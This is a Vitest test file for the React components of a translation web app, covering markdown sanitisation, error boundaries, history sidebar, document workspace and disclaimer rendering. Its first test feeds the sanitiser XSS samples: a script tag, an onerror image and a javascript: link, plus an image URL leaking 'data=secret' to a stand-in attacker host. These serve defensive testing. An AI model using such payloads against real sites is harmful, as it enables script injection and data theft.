import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it, vi } from "vitest";
import { I18nProvider } from "../i18n";
import type { HistorySummaryRecord, LanguageOption, TonePreset } from "../types";
import { parsePlainTextDocument } from "../utils/documents/plainTextDoc";
import { DisclaimerModal } from "./DisclaimerModal";
import { DocumentWorkspace } from "./DocumentWorkspace";
import { Dropdown } from "./Dropdown";
import { ErrorBoundary } from "./ErrorBoundary";
import { Footer } from "./Footer";
import { Header } from "./Header";
import { HistorySidebar } from "./HistorySidebar";
import { MarkdownPreview } from "./MarkdownPreview";

const SAMPLE_LANGUAGES: LanguageOption[] = [
  { code: "auto", label: "Auto Detect", native_label: "Auto" },
  { code: "ja", label: "Japanese", native_label: "日本語" },
  { code: "en", label: "English", native_label: "English" },
];

const SAMPLE_TONES: TonePreset[] = [
  { id: "standard", label: "Standard", description: "Default tone" },
  { id: "business", label: "Business", description: "Formal business tone" },
];

function renderWithI18n(node: React.ReactNode): string {
  return renderToStaticMarkup(<I18nProvider>{node}</I18nProvider>);
}

describe("React component rendering & security invariants", () => {
  it("sanitizes MarkdownPreview against raw HTML, external images, and javascript: links while allowing safe links and GFM tables", () => {
    const md = [
      "# Summary",
      "",
      "<script>alert('xss')</script>",
      "",
      '<img src="https://evil.example/pixel.gif" onerror="alert(1)" />',
      "",
      "![tracker](https://evil.example/leak?data=secret)",
      "",
      "[bad](javascript:alert(1))",
      "",
      "[safe](https://example.com/guide)",
      "",
      "| Col A | Col B |",
      "| ----- | ----- |",
      "| one   | two   |",
    ].join("\n");

    const html = renderToStaticMarkup(<MarkdownPreview content={md} />);

    expect(html).not.toContain("<script>");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("evil.example/leak");
    expect(html).not.toContain('node="');
    expect(html).toContain('href="https://example.com/guide"');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html).toContain('target="_blank"');
    expect(html).toContain("<span>bad</span>");
    expect(html).toContain("<table");
    expect(html).toContain("overflow-x-auto");
  });

  it("renders children normally in ErrorBoundary and displays an accessible fallback on error state", () => {
    const okHtml = renderToStaticMarkup(
      <ErrorBoundary>
        <div>Healthy child</div>
      </ErrorBoundary>,
    );
    expect(okHtml).toContain("Healthy child");

    const nextState = ErrorBoundary.getDerivedStateFromError();
    expect(nextState).toEqual({ hasError: true });

    const onError = vi.fn();
    const boundary = new ErrorBoundary({
      children: <div>Child</div>,
      title: "Display Error",
      description: "Saved history is safe.",
      retryLabel: "Retry Now",
      reloadLabel: "Reload Page",
      onError,
    });
    boundary.state = nextState;
    boundary.componentDidCatch(new Error("boom"), { componentStack: "\n at Broken" });
    expect(onError).toHaveBeenCalledTimes(1);

    const fallbackHtml = renderToStaticMarkup(boundary.render());
    expect(fallbackHtml).toContain('role="alert"');
    expect(fallbackHtml).toContain("Display Error");
    expect(fallbackHtml).toContain("Saved history is safe.");
    expect(fallbackHtml).toContain("Retry Now");
    expect(fallbackHtml).toContain("Reload Page");
  });

  it("renders Private Mode state indicator in Header", () => {
    const baseProps = {
      providers: [],
      activeProvider: null,
      selectedModel: "",
      availableModels: [],
      loadingModels: false,
      sidebarOpen: true,
      darkMode: false,
      onToggleSidebar: () => {},
      onToggleDarkMode: () => {},
      onTogglePrivateMode: () => {},
      onSelectProvider: () => {},
      onSelectModel: () => {},
      onRefreshModels: () => {},
    };

    const normalHtml = renderWithI18n(<Header {...baseProps} privateMode={false} />);
    expect(normalHtml).toContain('aria-pressed="false"');

    const privateHtml = renderWithI18n(<Header {...baseProps} privateMode={true} />);
    expect(privateHtml).toContain('aria-pressed="true"');
    expect(privateHtml).toContain("Private");
  });

  it("renders the shared Dropdown trigger with menu semantics and selected label", () => {
    const html = renderToStaticMarkup(
      <Dropdown
        options={[
          { value: "text", label: "Text" },
          { value: "document", label: "Document" },
        ]}
        value="document"
        onChange={() => {}}
        ariaLabel="Input mode"
      />,
    );

    expect(html).toContain('aria-haspopup="menu"');
    expect(html).toContain('aria-expanded="false"');
    expect(html).toContain('aria-label="Input mode: Document"');
    expect(html).toContain("Document");
    expect(html).not.toContain('role="menu"');
  });

  it("renders lightweight HistorySummaryRecord items, Private Mode banner, and memory-fallback notice in HistorySidebar", () => {
    const summary: HistorySummaryRecord = {
      id: "h-1",
      provider_id: "local-lm",
      provider_name: "Local LM",
      model_name: "Qwen 3",
      source_lang: "ja",
      target_lang: "en",
      source_preview: "お見積りの件についてご連絡いたしました。",
      translated_preview: "I am writing regarding the quotation.",
      tone: "business",
      is_favorite: true,
      qa_count: 4,
      created_at: "2026-12-08T00:00:00.000Z",
      updated_at: "2026-12-08T00:00:00.000Z",
    };

    const html = renderWithI18n(
      <HistorySidebar
        open={true}
        histories={[summary]}
        total={1}
        loading={false}
        selectedHistoryId="h-1"
        searchQuery=""
        onlyFavorites={false}
        privateMode={true}
        usingMemoryFallback={true}
        languages={SAMPLE_LANGUAGES}
        tones={SAMPLE_TONES}
        onClose={() => {}}
        onSearchChange={() => {}}
        onOnlyFavoritesChange={() => {}}
        onSelectHistory={() => {}}
        onNewTranslation={() => {}}
        onToggleFavorite={() => {}}
        onDeleteHistory={() => {}}
        onClearHistories={() => {}}
        onFetchFullHistories={async () => []}
      />,
    );

    expect(html).toContain("お見積りの件についてご連絡いたしました。");
    expect(html).toContain("I am writing regarding the quotation.");
    expect(html).toContain("Private Mode is active");
    expect(html).toContain("IndexedDB");
    expect(html).toContain(">4<");

    const closedHtml = renderWithI18n(
      <HistorySidebar
        open={false}
        histories={[summary]}
        total={1}
        loading={false}
        selectedHistoryId={null}
        searchQuery=""
        onlyFavorites={false}
        languages={SAMPLE_LANGUAGES}
        tones={SAMPLE_TONES}
        onClose={() => {}}
        onSearchChange={() => {}}
        onOnlyFavoritesChange={() => {}}
        onSelectHistory={() => {}}
        onNewTranslation={() => {}}
        onToggleFavorite={() => {}}
        onDeleteHistory={() => {}}
        onClearHistories={() => {}}
        onFetchFullHistories={async () => []}
      />,
    );
    expect(closedHtml).toBe("");
  });

  it("renders checkpoint resume banner in DocumentWorkspace when resumableChunks > 0", () => {
    const doc = parsePlainTextDocument(
      "Paragraph one.\n\nParagraph two.\n\nParagraph three.",
      "notes.txt",
      48,
      20,
    );
    const html = renderWithI18n(
      <DocumentWorkspace
        doc={doc}
        isParsing={false}
        parseError={null}
        isTranslating={false}
        progress={null}
        output={null}
        resumableChunks={2}
        staleSettings={[]}
        translateError={null}
        onSelectFile={() => {}}
        onClearDocument={() => {}}
        onTranslateDocument={() => {}}
        onResumeDocument={() => {}}
        onDiscardCheckpoint={() => {}}
        onStopDocumentTranslate={() => {}}
        onSendToTextWorkspace={() => {}}
      />,
    );

    expect(html).toContain("notes.txt");
    expect(html).toContain("Interrupted translation found");
    expect(html).toContain("Resume");
    expect(html).toContain("Discard");
  });

  it("renders Footer with site disclaimer on the left and software info on the right", () => {
    const html = renderWithI18n(<Footer onOpenDisclaimer={() => {}} />);
    expect(html).toContain("TsuteFumi");
    expect(html).toContain("Disclaimer");
    expect(html).toContain('aria-haspopup="dialog"');
    expect(html).toContain("License");
    expect(html).toContain("GitHub");
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html.indexOf("Disclaimer")).toBeLessThan(html.indexOf("Powered by"));
  });

  it("renders DisclaimerModal with accessible dialog semantics and usage notices", () => {
    const html = renderWithI18n(<DisclaimerModal onClose={() => {}} />);
    expect(html).toContain('role="dialog"');
    expect(html).toContain('aria-modal="true"');
    expect(html).toContain("Disclaimer &amp; Usage Notice");
    expect(html).toContain("without warranty of any kind");
    expect(html).toContain("1. No Warranty on Generated Output");
    expect(html).toContain("2. Limitation of Liability");
    expect(html).toContain("3. Input Data &amp; Browser History");
    expect(html).toContain("4. User Responsibility &amp; Service Availability");
  });
});
